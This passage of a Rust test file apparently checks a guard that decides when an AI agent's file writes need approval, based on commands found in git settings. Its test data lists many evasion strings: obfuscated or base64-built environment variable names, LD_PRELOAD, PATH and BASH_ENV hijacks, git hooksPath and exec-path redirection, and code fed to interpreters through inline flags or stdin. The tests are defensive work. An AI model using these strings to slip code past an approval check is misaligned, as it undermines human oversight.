        for value in ["cmd /d /ccd tools&t.bat", "cmd /c cd tools&t.bat"] {
            assert!(asks_with_no_rules(value, "tools/t.bat"), "{value}");
            assert!(!asks_with_no_rules(value, "src/a.rs"), "{value}");
        }
        assert!(!asks_with_no_rules(
            "cmd /c \"echo tools&t.bat\"",
            "tools/t.bat"
        ));
    }

    #[test]
    fn agp_13_cmd_folder_changes_without_a_space_are_cut_at_every_cmd_separator() {
        for inner in [
            "cd\\tools&t.bat",
            "cd/dtools&t.bat",
            "cd\\tools>x&t.bat",
            "pushd\\tools&t.bat",
            "chdir\\tools&&t.bat",
            "cd\ttools&t.bat",
        ] {
            let value = format!("cmd //c \"{inner}\"");
            assert!(asks_with_no_rules(&value, "tools/t.bat"), "{value}");
            assert!(!asks_with_no_rules(&value, "src/a.rs"), "{value}");
        }
        assert!(asks_with_no_rules(
            "cmd //c \"cd\\tools(t.bat)\"",
            "tools/t.bat"
        ));
        assert!(asks_with_no_rules(
            "cmd //c \"cd\tools&t.bat\"",
            "ools/t.bat"
        ));
        assert!(!asks_with_no_rules(
            "cmd //c \"cd\tools&t.bat\"",
            "tools/t.bat"
        ));
    }

    #[test]
    fn agp_13_setting_home_git_dir_cdpath_or_cdable_vars_fails_closed() {
        for value in [
            "HOME=tools; sh $HOME/t.sh",
            "HOME=tools; sh ~/t.sh",
            "export HOME=tools; sh $HOME/t.sh",
            "HOME=tools sh -c 'sh ~/t.sh'",
            "HOME=tools; cd; ./t.sh",
            "read HOME <<< tools; sh $HOME/t.sh",
            "for HOME in tools; do sh $HOME/t.sh; done",
            "declare HOME=tools; sh $HOME/t.sh",
            "printf -v HOME tools; sh $HOME/t.sh",
            "cd tools && HOME=$PWD sh -c 'sh $HOME/t.sh'",
            ": ${HOME:=tools}; sh $HOME/t.sh",
            "GIT_DIR=tools; sh $GIT_DIR/t.sh",
            "USERPROFILE=tools cmd /c %USERPROFILE%\\t.bat",
            "cmd /d /c \"set USERPROFILE=tools&& call %^USERPROFILE%\\t.bat\"",
            "pwsh -c '$env:HOME=\"tools\"; & $env:HOME/t.ps1'",
            "pwsh -c '${env:HOME} = \"tools\"; & ${env:HOME}/t.ps1'",
            "pwsh -c 'Set-Item env:HOME tools; & $env:HOME/t.ps1'",
            "pwsh -c \"[Environment]::SetEnvironmentVariable('HOME', 'tools')\"",
            "export CD\"\"PATH=tools; cd t && ./t.sh",
            "typeset -x CD\\PATH=tools; cd t; ./t.sh",
            "export HO''ME=tools; sh $HOME/t.sh",
            "shopt -s cdable_vars; z=tools; cd z && ./t.sh",
            "BASH_ENV=$x bash -c true",
            "BASH_ENV=tools/t.sh bash -c true",
            "ENV=tools/t.sh sh -c true",
            "PROMPT_COMMAND=./t.sh bash -i",
            "ZDOTDIR=tools zsh -c true",
            "pwsh -c '$env:BASH_ENV=\"t.sh\"; bash -c true'",
            "pwsh -c '$userprofile = \"tools\"; & $userprofile/t.ps1'",
            "pwsh -c '$GIT_DIR += \"x\"'",
            "pwsh -c 'Set-Variable HOME tools -Force; & $HOME/t.ps1'",
            "setx HOME tools",
        ] {
            assert!(asks_everywhere(value), "{value}");
        }
        for value in [
            "sh $HOME/t.sh",
            "code --wait --user-data-dir=$HOME/.vscode-git",
            "pwsh -c 'Get-ChildItem $env:HOME/t.ps1'",
            "pwsh -c 'Write-Output $env:HOME'",
            "pwsh -c 'Get-ChildItem ${env:USERPROFILE}/t.ps1'",
            "sh /home/me/t.sh",
            "env FOO=1 git status",
            "/usr/bin/env git status",
            "NODE_ENV=production git status",
        ] {
            assert!(!asks_everywhere(value), "{value}");
        }
    }

    fn setting_fails_closed(value: &str) -> bool {
        read_fsmonitor(value).too_many.is_some()
    }

    fn values_that_stay_readable(values: &[&'static str]) -> Vec<&'static str> {
        values
            .iter()
            .copied()
            .filter(|value| !setting_fails_closed(value))
            .collect()
    }

    fn values_that_fail_closed(values: &[&'static str]) -> Vec<&'static str> {
        values
            .iter()
            .copied()
            .filter(|value| setting_fails_closed(value))
            .collect()
    }

    const NOTHING: &[&str] = &[];

    #[test]
    fn agp_13_a_variable_name_built_in_sh_fails_closed() {
        let open = values_that_stay_readable(&[
            "export {USER,}PROFILE=tools; sh $USERPROFILE/t.sh",
            "export USER${x}PROFILE=tools; sh $USERPROFILE/t.sh",
            "export {H,}OME=tools; sh ~/t.sh",
            "export {H..H}OME=tools; sh ~/t.sh",
            "export H${x}OME=tools; sh ~/t.sh",
            "export $'HO\\x4dE=tools'; sh ~/t.sh",
            "export HO\\\nME=tools; sh ~/t.sh",
            "export for H${x}OME=tools; sh ~/t.sh",
            "export $(echo SE9NRT10b29scw==|base64 -d); sh ~/t.sh",
            "export `echo SE9NRT10b29scw==|base64 -d`; sh ~/t.sh",
            "export FOO=$(echo eCBIT01FPXRvb2xz|base64 -d); sh ~/t.sh",
            "declare HO${x}ME=tools; sh ~/t.sh",
            "typeset -x {H,}OME=tools; sh ~/t.sh",
            "readonly H${x}OME=tools; sh ~/t.sh",
            "printf -v HO${x}ME tools; sh ~/t.sh",
            "printf -vHOME tools; sh ~/t.sh",
            "printf {-v,H${x}OME} tools; sh ~/t.sh",
            "read HO${x}ME < f; sh ~/t.sh",
            "mapfile -t HO${x}ME < f; sh ~/t.sh",
            "env {H,}OME=tools sh ~/t.sh",
            "env -u FOO H${x}OME=tools sh ~/t.sh",
            "env FOO=$(echo eCBIT01FPXRvb2xz|base64 -d) sh ~/t.sh",
            "v=HO; v+=ME; : ${!v:=tools}; sh ~/t.sh",
            "eval {H,}OME=tools; sh ~/t.sh",
            "sh -c 'export H${x}OME=tools; sh ~/t.sh'",
            "git -c alias.x='!export H${x}OME=tools; sh ~/t.sh' x",
        ]);
        assert_eq!(open, NOTHING);
    }

    #[test]
    fn agp_13_a_variable_name_built_in_powershell_or_cmd_fails_closed() {
        let open = values_that_stay_readable(&[
            "pwsh -c '[Environment]::SetEnvironmentVariable(\"HO\"+\"ME\",\"tools\"); sh ~/t.sh'",
            "pwsh -c '[Environment]::(\"SetEnv\"+\"ironmentVariable\")(\"HO\"+\"ME\",\"tools\")'",
            "pwsh -c 'Set-Item (\"env:HO\"+\"ME\") tools; sh ~/t.sh'",
            "pwsh -c 'Set-Item (\"env:{0}{1}\" -f \"HO\",\"ME\") tools; sh ~/t.sh'",
            "pwsh -c 'New-Item env:/HOME -Value tools; sh ~/t.sh'",
            "pwsh -c 'Get-Item env:HO* | Set-Item -Value tools; sh ~/t.sh'",
            "pwsh -c 'cd env:; Set-Content (\"HO\"+\"ME\") tools; sh ~/t.sh'",
            "pwsh -c '$env:HOME, $x = \"tools\", 1; sh ~/t.sh'",
            "cmd /c \"set HO%x%ME=tools& sh ~/t.sh\"",
            "cmd /c \"set,HO%x%ME=tools& sh ~/t.sh\"",
            "cmd /v:on /c \"set !x!ME=tools& sh ~/t.sh\"",
            "cmd /c \"for /f %i in (f) do set %i\"",
            "setx HO%x%ME tools",
        ]);
        assert_eq!(open, NOTHING);
    }

    #[test]
    fn agp_13_a_file_read_into_the_shell_fails_closed() {
        let open = values_that_stay_readable(&[
            "set -a; . ./env; sh ~/t.sh",
            "set -o allexport; source ./env; sh ~/t.sh",
            "if true; then . ./env; fi; sh ~/t.sh",
            "bash -lc 'source tools/env && sh ~/t.sh'",
            "pwsh -c '. ./env.ps1; sh ~/t.sh'",
        ]);
        assert_eq!(open, NOTHING);
    }

    #[test]
    fn agp_13_a_variable_that_makes_programs_load_code_fails_closed() {
        let open = values_that_stay_readable(&[
            "PATH=tools:$PATH t",
            "PATH+=:tools; t",
            "PATH[0]=tools; t",
            ": ${PATH:=tools}; t",
            "read PATH < f; t",
            "fish -c 'set -x PATH tools; t'",
            "PYTHONPATH=tools python3 -m x",
            "env PYTHONPATH=tools python3 -m x",
            "PYTHONSTARTUP=t.py python3 x.py",
            "RUBYOPT=-r./tools/x ruby app.rb",
            "RUBYLIB=tools ruby app.rb",
            "PERL5LIB=tools PERL5OPT=-Mx perl app.pl",
            "LUA_INIT=@tools/x.lua lua app.lua",
            "LUA_INIT_5_4=@tools/x.lua lua app.lua",
            "LUA_PATH='tools/?.lua' lua app.lua",
            "NODE_OPTIONS=--require=./tools/x.js node app.js",
            "NODE_PATH=tools node app.js",
            "LD_PRELOAD=tools/x.so ls",
            "LD_LIBRARY_PATH=tools ls",
            "XDG_CONFIG_HOME=tools git status",
            "GIT_EXEC_PATH=tools git q",
            "GIT_TEMPLATE_DIR=tools git init",
            "GIT_CONFIG_GLOBAL=tools/c git status",
            "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.pager GIT_CONFIG_VALUE_0=x git log",
            "cmd /c \"set PATH=tools;%PATH%& t\"",
            "pwsh -c '$env:PATH=\"tools;\"+$env:PATH; t'",
        ]);
        assert_eq!(open, NOTHING);
    }

    #[test]
    fn agp_13_the_value_of_a_variable_that_names_a_command_is_read_as_a_command() {
        let open = values_that_stay_readable(&[
            "GIT_PAGER='python -c x' git log",
            "GIT_EDITOR='cd $x; ./t.sh' git commit",
            "GIT_SSH_COMMAND='export H${x}OME=tools; sh ~/t.sh' git fetch",
            "cmd /c \"set GIT_PAGER=python -c x& git log\"",
            "pwsh -c '$env:GIT_PAGER=\"t\"; git log'",
            "GIT_PAGER+='; t' git log",
        ]);
        assert_eq!(open, NOTHING);
        assert_eq!(
            asks_in_one_repo(&[
                ("GIT_PAGER='python -m tools.x' git log", "tools/x.py"),
                ("GIT_PAGER='python -m tools.x' git log", "src/a.rs"),
            ]),
            [true, false]
        );
    }

    #[test]
    fn agp_13_modules_and_preloaded_files_are_places() {
        let checks = [
            ("python3 -m tools.x", "tools/x.py"),
            ("python3 -um tools.x", "tools/x/__init__.py"),
            ("python3 -mtools.x", "tools/x/__main__.py"),
            ("python3 -m tools.x", "tools/__init__.py"),
            ("python3 -m cProfile -m tools.x", "tools/x.py"),
            ("sh -c 'python3 -m tools.x'", "tools/x.py"),
            ("ruby -r./tools/x ~/app.rb", "tools/x.rb"),
            ("ruby -w -I tools -r x ~/app.rb", "tools/x.rb"),
            ("lua -l tools.x ~/app.lua", "tools/x.lua"),
            ("lua -ltools.x ~/app.lua", "tools/x/init.lua"),
            ("node -r ./tools/x ~/app.js", "tools/x.js"),
            ("node --import ./tools/x.mjs ~/app.js", "tools/x.mjs"),
            ("perl -Itools ~/app.pl", "tools/X.pm"),
        ];
        assert_eq!(asks_in_one_repo(&checks), [true; 13]);
        assert_eq!(
            asks_in_one_repo(&[
                ("python3 -m tools.x", "src/a.rs"),
                ("ruby -r./tools/x ~/app.rb", "src/a.rs"),
                ("python -m json.tool", "tools/x.py"),
            ]),
            [false; 3]
        );
    }

    #[test]
    fn agp_13_a_module_or_a_preloaded_file_whose_name_cannot_be_read_fails_closed() {
        let open = values_that_stay_readable(&[
            "python3 -m {tools.x,y}",
            "python -m timeit 'import x'",
            "ruby -r{./tools/x,y} ~/app.rb",
            "ruby -r$x ~/app.rb",
            "node --require $x ~/app.js",
            "node --import file:///C:/w/tools/x.mjs ~/app.js",
            "lua -l tools?x ~/app.lua",
            "perl -I$x ~/app.pl",
        ]);
        assert_eq!(open, NOTHING);
    }

    #[test]
    fn agp_13_git_options_that_name_settings_or_programs_elsewhere_fail_closed() {
        let open = values_that_stay_readable(&[
            "git -c include.path=../tools/c status",
            "git -c includeIf.gitdir:/.path=../tools/c status",
            "git -c co${x}re.pager=t log",
            "git --config-env=core.pager=X log",
            "git --config-env core.pager=X log",
            "git --exec-path=src/../tools q",
            "git --exec-path=$x q",
            "git -C src --git-dir=../tools/g status",
            "git -C src --git-dir=g status",
            "cd src && git --git-dir=g status",
            "git --git-dir=$GIT_DIR/x status",
            "git --git-dir=src/../tools/g status",
            "git --work-tree=src/../tools status",
        ]);
        assert_eq!(open, NOTHING);
    }

    #[test]
    fn agp_13_a_git_folder_whose_own_settings_exist_in_the_workspace_fails_closed() {
        let (_dir, ws, root) = repo("");
        std::fs::create_dir_all(root.join("tools").join("g")).unwrap();
        std::fs::write(root.join("tools").join("g").join("config"), "x").unwrap();
        let absolute = format!(
            "git --git-dir={}/tools/g status",
            root.to_string_lossy().replace('\\', "/")
        );
        for (value, expected) in [
            ("git --git-dir=tools/g status", true),
            ("git --git-dir tools/g status", true),
            ("sh -c 'git --git-dir=./tools/g/ status'", true),
            (absolute.as_str(), true),
            ("git --git-dir=tools/other status", false),
        ] {
            std::fs::write(root.join(".git").join("config"), in_git_config(value)).unwrap();
            let asks = evaluate_on_disk(rules(), &ws, &[], "write_file", "src/a.rs").decision
                == Decision::RequireApproval;
            assert_eq!(asks, expected, "{value}");
        }
    }

    #[test]
    fn agp_13_ordinary_variables_modules_and_git_options_stay_readable() {
        let closed = values_that_fail_closed(&[
            "GIT_PAGER=cat git log",
            "GIT_EDITOR=true git rebase --continue",
            "GIT_SEQUENCE_EDITOR=: git rebase -i --autosquash",
            "GIT_SSH_COMMAND='ssh -i ~/.ssh/id_ed25519' git fetch",
            "GIT_CONFIG_NOSYSTEM=1 git status",
            "LESS=FRX less",
            "env LANG=C git status",
            "export LESS=FRX; less",
            "!f() { local b=$(git branch --show-current); git push origin \"$b\"; }; f",
            "!git branch | while read b; do git log -1 $b; done",
            "!git ls-files | while read -r path; do echo \"$path\"; done",
            "!git add . && git commit -m wip",
            "!echo $PATH",
            "cmd /c \"set PATH\"",
            "printf '%s\\n' x",
            "set -eu; git fetch",
            "vim -c 'set statusline=%f'",
            "python -m json.tool",
            "python -W ignore -m pytest",
            "ruby -rjson ~/bin/x.rb",
            "node -r dotenv/config ~/bin/x.js",
            "git --git-dir=.git --work-tree=. status",
            "git --exec-path=C:/other/git-core status",
        ]);
        assert_eq!(closed, NOTHING);
    }

    #[test]
    fn agp_13_variable_names_taken_from_input_fail_closed() {
        let open = values_that_stay_readable(&[
            "cat f | xargs -I@ env @ sh ~/t.sh",
            "cat f | xargs -Ix env x sh ~/t.sh",
            "cat f|xargs -rI@ sh -c 'export @; sh ~/t.sh'",
            "cat f | xargs --replace=Z env Z sh ~/t.sh",
            "read -raPATH < f; t",
            "wait -np H${x}OME; sh ~/t.sh",
            "printf -vPATH tools; t",
            "cmd /c \"set/pPATH=<f& t\"",
        ]);
        assert_eq!(open, NOTHING);
    }

    #[test]
    fn agp_13_env_options_that_hold_or_remove_a_lookup_variable_fail_closed() {
        let open = values_that_stay_readable(&[
            "env -iS'PATH=tools t'",
            "env -SPYTHONPATH=tools python3 -m x",
            "env --split-string='PATH=tools t'",
            "env -P tools t",
            "env -u PATH t",
            "env -iuPATH t",
            "env --unset=PATH t",
            "unset PATH; t",
        ]);
        assert_eq!(open, NOTHING);
    }

    #[test]
    fn agp_13_setters_that_only_one_shell_has_fail_closed() {
        let open = values_that_stay_readable(&[
            "cmd /c \"path tools& t\"",
            "cmd /c \"path;tools& t\"",
            "cmd /c \"if 1==1 path tools& t\"",
            "cmd /c \"if echo==echo path tools& t\"",
            "cmd /c \"for %i in (x echo y) do path tools& t\"",
            "fish -c 'fish_add_path tools; t'",
            "zsh -c 'set -A path tools; t'",
            "zsh -c 'print -rv H$x tools; sh ~/t.sh'",
            "zsh -c 'integer H$x=1; sh ~/t.sh'",
            "zsh -c 'module_path=(tools); zmodload t'",
            "pwsh -c 'New-PSDrive z environment x; si z:PATH tools; t'",
            "reg add HKCU\\Environment /v Path /d tools /f",
            ": ${BASH_ENV:=tools/t.sh}; export BASH_ENV; bash -c :",
            "alias e=export\ne H${x}OME=tools\nsh ~/t.sh",
            "enable -f ./tools/t.so t; t",
        ]);
        assert_eq!(open, NOTHING);
    }

    #[test]
    fn agp_13_a_module_is_found_past_redirects_other_program_names_and_versions() {
        let checks = [
            ("python3 2>/dev/null -m tools.x", "tools/x.py"),
            ("python3 2>&1 -m tools.x", "tools/x.py"),
            ("python3 &>f -m tools.x", "tools/x.py"),
            ("python3 -m >f tools.x", "tools/x.py"),
            ("python3 < <(cat f) -m tools.x", "tools/x.py"),
            ("python3.13t -m tools.x", "tools/x.py"),
            ("pytest node -p tools.x", "tools/x.py"),
            ("python3 -m gunicorn tools.x:app", "tools/x.py"),
            ("python3 -m tools.x", "tools.py"),
            ("python3 -m unittest tools.x.Case.test", "tools/x.py"),
            ("python3 -m tools.x", "tools/__pycache__/x.cpython-312.pyc"),
            ("ruby -KuItools -rx ~/app.rb", "tools/x.rb"),
            ("irb -fr./tools/x", "tools/x.rb"),
            ("rake -ftools/x", "tools/x"),
            ("perl -dItools ~/app.pl", "tools/X.pm"),
            ("node -c -r ./tools/x ~/app.js", "tools/x.js"),
            ("node -r pack/lib ~/app.js", "node_modules/pack/lib.js"),
        ];
        assert_eq!(asks_in_one_repo(&checks), [true; 17]);
    }

    #[test]
    fn agp_13_a_loaded_name_built_from_braces_or_variables_fails_closed() {
        let open = values_that_stay_readable(&[
            "python3 -m tools{.t,}",
            "python3 -{m,x} tools.t",
            "python3 2>&1 -m $x",
            "python3 -m coverage run -m \"$x\"",
            "pytest -p $x",
            "node inspect -r $x ~/app.js",
            "node --import '#t' ~/app.js",
        ]);
        assert_eq!(open, NOTHING);
    }

    #[test]
    fn agp_13_git_folders_that_hold_hooks_are_places() {
        let checks = [
            ("git -c core.hooksPath=tools commit", "tools/pre-commit"),
            ("git -c CORE.HOOKSPATH=./tools commit", "tools/pre-commit"),
            ("git init --template=tools", "tools/hooks/post-checkout"),
            ("git init -q --templ tools", "tools/hooks/post-checkout"),
            (
                "git clone git --template=tools",
                "tools/hooks/post-checkout",
            ),
            ("git clone -qccore.hooksPath=tools u", "tools/post-checkout"),
            ("git 2>/dev/null --exec-path=tools q", "tools/git-q"),
        ];
        assert_eq!(asks_in_one_repo(&checks), [true; 7]);
        let open = values_that_stay_readable(&[
            "git config include.path ../tools/c; git status",
            "git -c core.hooksPath=$x commit",
            "git clone --config=$x u",
            "git clone git --template=$x",
        ]);
        assert_eq!(open, NOTHING);
    }

    #[test]
    fn agp_13_ordinary_words_that_look_like_setters_or_modules_stay_readable() {
        let closed = values_that_fail_closed(&[
            "!git log @{upstream}..HEAD",
            "!git show stash@{0}",
            "!git branch | xargs -I{} git branch -d {}",
            "!git ls-files | xargs -I% echo %",
            "!git fetch & wait $!",
            "!unset GIT_PAGER; git log",
            "env -u GIT_PAGER git log",
            "!f() { read -p \"message: \" m && git commit -m \"$m\"; }; f",
            "!git commit -m \"read the env file, set the path\"",
            "!git config --get-regexp ^alias",
            "cmd /c echo the path is x",
            "python -m black src",
            "python -m pytest -p no:cacheprovider",
            "pytest -m \"not slow\"",
            "git init --initial-branch=main",
            "git clone --depth 1",
            "git -c user.name=me -c user.email=me@x.y commit",
        ]);
        assert_eq!(closed, NOTHING);
    }

    fn read_quickly(values: &[String]) {
        for value in values {
            let started = std::time::Instant::now();
            read_fsmonitor(value);
            let took = started.elapsed();
            let shown: String = value.chars().take(40).collect();
            assert!(took < std::time::Duration::from_secs(2), "{shown} {took:?}");
        }
    }

    #[test]
    fn agp_13_code_loaded_deeper_than_settings_are_read_asks_and_plain_aliases_do_not() {
        let nested = |inner: &str| {
            let mut deep = inner.to_owned();
            for _ in 0..MAX_NESTED_SETTINGS + 4 {
                let quoted = deep.replace('\\', "\\\\").replace(' ', "\\ ");
                deep = format!("!git -c alias.x={quoted} x");
            }
            deep
        };
        let asks = |inner: &str| {
            judged_in(
                &in_git_config(&nested(inner)),
                &[],
                "write_file",
                "src/a.rs",
            ) == Decision::RequireApproval
        };
        for inner in [
            "!git -c include.path=tools/c status",
            "!git --exec-path=tools q",
            "!git --work-tree=tools status",
            "!git -c core.hooksPath=tools status",
            "!python3 -m tools.x",
            "!PAGER=tools/t.sh git log",
        ] {
            assert!(asks(inner), "{inner}");
        }
        for inner in ["!tools/t.sh", "!ls"] {
            assert!(!asks(inner), "{inner}");
        }
    }

    #[test]
    fn agp_13_many_setters_and_modules_are_read_quickly() {
        read_quickly(&[
            "export A=1 ".repeat(1300),
            "PAGER=a set ".repeat(1300),
            format!("python -m {}", "a.".repeat(8000)),
        ]);
    }

    #[test]
    fn agp_13_many_modules_and_replaced_signs_are_read_quickly() {
        read_quickly(&[
            "python -m a.b ".repeat(1100),
            format!("{}{}", "xargs -Ix ".repeat(8), "x ".repeat(8000)),
        ]);
    }

    #[test]
    fn agp_13_tilde_forms_other_than_home_and_the_working_folder_fail_closed() {
        for value in [
            "sh ~0/tools/t.sh",
            "sh ~1/t.sh",
            "sh ~+1/t.sh",
            "sh ~+0/tools/t.sh",
            "sh ~+12//tools/t.sh",
            "sh ~-0/t.sh",
            "cd ~0/tools && ./t.sh",
            "sh ~root/t.sh",
            "sh --rcfile=~x/t",
        ] {
            assert!(asks_everywhere(value), "{value}");
        }
        for value in [
            "sh ~/t.sh",
            "sh ~+/tools/t.sh",
            "cd ~ && sh t.sh",
            "git log HEAD~1",
        ] {
            assert!(!asks_everywhere(value), "{value}");
        }
        for value in [
            "sh \"~/t.sh\"",
            "sh '~'/t.sh",
            "sh \\~/t.sh",
            "cmd /c '~\\t.bat'",
        ] {
            let target = if value.contains("bat") {
                "./~/t.bat"
            } else {
                "./~/t.sh"
            };
            assert!(asks_with_no_rules(value, target), "{value}");
            assert!(!asks_with_no_rules(value, "src/a.rs"), "{value}");
        }
        assert!(!asks_with_no_rules("sh ~/t.sh", "./~/t.sh"));
    }

    #[test]
    fn agp_13_a_variable_after_any_wrapper_or_in_a_shell_startup_variable_fails_closed() {
        for value in [
            "timeout 5 $x",
            "nice -n 1 $x",
            "timeout 5 ${x}",
            "exec -a n $x",
            "command -p $x",
            "stdbuf -oL $x",
            "time -p $x",
            "sudo -u u $x",
            "setsid -w $x",
            "xargs -a /dev/null $x",
            "flock /tmp/l $x",
            "nice -n 1 timeout 5 $x",
            "timeout 5 `echo t.sh`",
            "start /b $x",
            "sudo --user u $x",
            "sudo -Eu root $x",
            "start \"t\" %x%",
            "start \"t\" $x",
            "env -u A $x",
            "timeout -s KILL 5 $x",
            "nice --adjustment 5 $x",
        ] {
            assert!(asks_everywhere(value), "{value}");
        }
        for value in [
            "exec git \"$@\"",
            "timeout 5 git status",
            "xargs -0 git add",
            "nice -n 1 git gc",
            "command -v git",
            "sudo --user u git status",
            "nice -n 5 ${HOME}/bin/tool",
            "start \"t\" git status",
        ] {
            assert!(!asks_everywhere(value), "{value}");
        }
    }

    #[test]
    fn agp_13_inline_code_of_other_languages_fails_closed() {
        for value in [
            "python -c \"import os; os.chdir('tools')\"",
            "python3 -Bc 'x'",
            "py -3 -c 'x'",
            "python -W ignore -c 'x'",
            "node -e \"process.chdir('tools')\"",
            "node --eval=x",
            "node -p x",
            "nodejs --print x",
            "bun -e x",
            "deno eval x",
            "ruby -e 'Dir.chdir(\"tools\")'",
            "perl -ne 'x'",
            "perl -E 'x'",
            "php -r 'x'",
            "awk 'BEGIN{system(\"cd tools; ./t.sh\")}'",
            "gawk '{ \"date\" | getline d }'",
            "awk '{ print | \"sh\" }'",
            "find tools -name t.sh -exec sh {} ;",
            "find tools -execdir sh {} +",
            "find tools -ok sh {} ;",
            "find tools -okdir sh {} ;",
            "script -qc 'cd tools; ./t.sh' /dev/null",
            "script --command x /dev/null",
            "timeout 5 python -c x",
            "env -S '${x} y'",
            "perl -M'strict;system(1)' x.pl",
            "node --import 'data:text/javascript,process.chdir(1)' x.js",
            "lua -e x",
            "Rscript -e x",
            "julia -e x",
            "osascript -e x",
            "groovy -e x",
        ] {
            assert!(asks_everywhere(value), "{value}");
        }
        for value in [
            "python tools/x.py -c y",
            "python -m pytest -c pytest.ini",
            "node tools/x.js -e",
            "awk '{print $1}' f",
            "find . -name x",
            "perl tools/x.pl",
            "script -q /dev/null",
        ] {
            assert!(!asks_everywhere(value), "{value}");
        }
    }

    #[test]
    fn agp_13_home_and_userprofile_both_name_the_profile_folder_and_userprofile_is_known() {
        let homes = home_folders_from(|name| match name {
            "USERPROFILE" => Some("C:\\Users\\dev".into()),
            "HOME" => Some("D:\\home".into()),
            _ => None,
        });
        assert_eq!(
            homes,
            [PathBuf::from("C:\\Users\\dev"), PathBuf::from("D:\\home")]
        );
        let same = home_folders_from(|name| match name {
            "USERPROFILE" => Some("C:\\Users\\dev".into()),
            "HOME" => Some("c:/users/dev".into()),
            _ => None,
        });
        assert_eq!(same, [PathBuf::from("C:\\Users\\dev")]);
        let top = Path::new("C:\\w");
        assert_eq!(
            expanded_places_in(&homes, top, "~/t.sh", false),
            [
                PathBuf::from("C:\\Users\\dev\\t.sh"),
                PathBuf::from("D:\\home\\t.sh")
            ]
        );
        assert_eq!(
            expanded_places_in(&homes, top, "~/t.sh", true).last(),
            Some(&top.join("~/t.sh"))
        );
        assert_eq!(
            expanded_places_in(&homes, top, "x/t.sh", true),
            [top.join("x/t.sh")]
        );
        let files = outside_setting_files_from(|name| match name {
            "USERPROFILE" => Some("C:\\Users\\dev".into()),
            "HOME" => Some("D:\\home".into()),
            _ => None,
        });
        assert!(files.contains(&PathBuf::from("C:\\Users\\dev").join(".gitconfig")));
        assert!(files.contains(&PathBuf::from("D:\\home").join(".gitconfig")));
        let profile_file = setting_place(top, "~/t.sh");
        for value in ["sh $USERPROFILE/t.sh", "sh ${USERPROFILE}/t.sh"] {
            let code = read_fsmonitor(value);
            assert!(
                code.places.iter().any(|(place, _)| *place == profile_file),
                "{value}"
            );
            assert!(code.too_many.is_none(), "{value}");
            assert!(!asks_everywhere(value), "{value}");
        }
        assert!(!has_unknown_variable("$USERPROFILE/x"));
        assert!(has_unknown_variable("$USERPROFILEx/x"));
    }

    fn asks_in_one_repo(checks: &[(&str, &str)]) -> Vec<bool> {
        let (_dir, ws, root) = repo("");
        checks
            .iter()
            .map(|(value, target)| {
                std::fs::write(root.join(".git").join("config"), in_git_config(value)).unwrap();
                evaluate_on_disk(rules(), &ws, &[], "write_file", target).decision
                    == Decision::RequireApproval
            })
            .collect()
    }

    fn fails_closed_reading(value: &str, cdpath: bool) -> bool {
        readings_of(value)
            .iter()
            .any(|text| unreadable_part(text, 0, cdpath).is_some())
    }

    fn fails_closed(value: &str) -> bool {
        fails_closed_reading(value, false)
    }

    fn fails_closed_with_cdpath(value: &str) -> bool {
        fails_closed_reading(value, true)
    }

    #[test]
    fn agp_13_code_an_interpreter_reads_from_its_input_fails_closed() {
        for value in [
            "echo 'import os' | python",
            "echo x | python3 -u",
            "cat tools/t.py | py -3",
            "python3 - <<EOF\nimport os\nEOF",
            "python <<< 'import os'",
            "python < tools/t.py",
            "python 0< tools/t.py",
            "< tools/t.py python",
            "py -",
            "python -- -",
            "python -i tools/t.py",
            "python /dev/stdin",
            "python CON",
            "node < x.js",
            "node -",
            "node --interactive",
            "node -r ./hook.js",
            "nodejs - < x.js",
            "bun -",
            "deno run -",
            "deno repl",
            "perl -x",
            "echo x | perl -x",
            "perl -d tools/t.pl",
            "ruby < x.rb",
            "php",
            "php -a",
            "php -f -",
            "lua -",
            "luajit -i",
            "julia -i",
            "Rscript -",
            "osascript",
            "groovy -",
            "irb",
            "tclsh < t.tcl",
            "timeout 5 python -",
            "env python -",
            "xargs python",
            "env -S 'python -'",
            "cmd /c python - < t.py",
            "cmd /c \"type t.py | python\"",
            "sh -c 'python3 - <<EOF\nimport os\nEOF'",
            "P\"YTHON\".EXE -",
            "C:/Python311/python.exe -",
            "C:\\Python311\\python.exe -",
            "C:\\Python311\\python.exe -c x",
            "\"C:\\Program Files\\nodejs\\node.exe\" < x.js",
            "python $(echo -)",
            "python $x",
            "python -X dev -",
            "python -m -",
            "echo x | python -W ignore",
            "julia -E x",
            "julia --eval x",
        ] {
            assert!(fails_closed(value), "{value}");
        }
        for value in [
            "python --version",
            "python -V",
            "node -v",
            "node --version",
            "php -v",
            "ruby -v",
            "py -0p",
            "echo x | python tools/x.py",
            "python -m pytest",
            "python -mfsmmod",
            "node tools/x.js -",
            "python tools/x.py -",
            "py -3 tools/x.py",
            "perl tools/x.pl",
            "deno run x.ts",
            "deno fmt",
            "bun install",
            "php -f tools/x.php",
            "Rscript --vanilla tools/x.R",
            "Rscript --file=tools/x.R",
            "node -xc 'sh x'",
            "command -v python",
            "cat x | grep python",
            "echo python",
            "python tools/x.py 2>&1",
            "python ~/bin/difftool.py local remote",
            "C:\\Python311\\python.exe tools/x.py",
        ] {
            assert!(!fails_closed(value), "{value}");
        }
        assert_eq!(
            asks_in_one_repo(&[
                ("echo 'import os' | python", "src/a.rs"),
                ("python3 - <<EOF\nimport os\nEOF", "src/a.rs"),
                ("echo x | python tools/x.py", "src/a.rs"),
            ]),
            [true, true, false]
        );
    }

    #[test]
    fn agp_13_powershell_and_windows_powershell_reading_code_from_input_fail_closed() {
        for program in ["pwsh", "powershell", "powershell.exe", "PowerShell.EXE"] {
            for form in [
                "'cd tools; ./t.ps1' | {p} -",
                "Get-Content t.ps1 | {p} -NoProfile -Command -",
                "{p} -Command -",
                "{p} -c -",
                "{p} /Command -",
                "{p} -Command:-",
                "{p} -File -",
                "{p} -NoProfile -",
                "echo 'cd tools' | {p}",
                "{p} -NoProfile < t.ps1",
                "cmd /c \"type t.ps1 | {p} -\"",
                "timeout 5 {p} -c -",
            ] {
                let value = form.replace("{p}", program);
                assert!(fails_closed(&value), "{value}");
            }
            for form in [
                "{p} -NoProfile -Command x",
                "{p} -File fsm.ps1",
                "{p} -nop -ex bypass fsm.ps1",
                "echo x | {p} -c 'Write-Output $input'",
            ] {
                let value = form.replace("{p}", program);
                assert!(!fails_closed(&value), "{value}");
            }
        }
        assert_eq!(
            asks_in_one_repo(&[
                ("'cd tools; ./t.ps1' | powershell -", "src/a.rs"),
                ("powershell.exe -NoProfile -File fsm.ps1", "src/a.rs"),
            ]),
            [true, false]
        );
    }

    #[test]
    fn agp_13_windows_powershell_names_fail_closed_like_pwsh() {
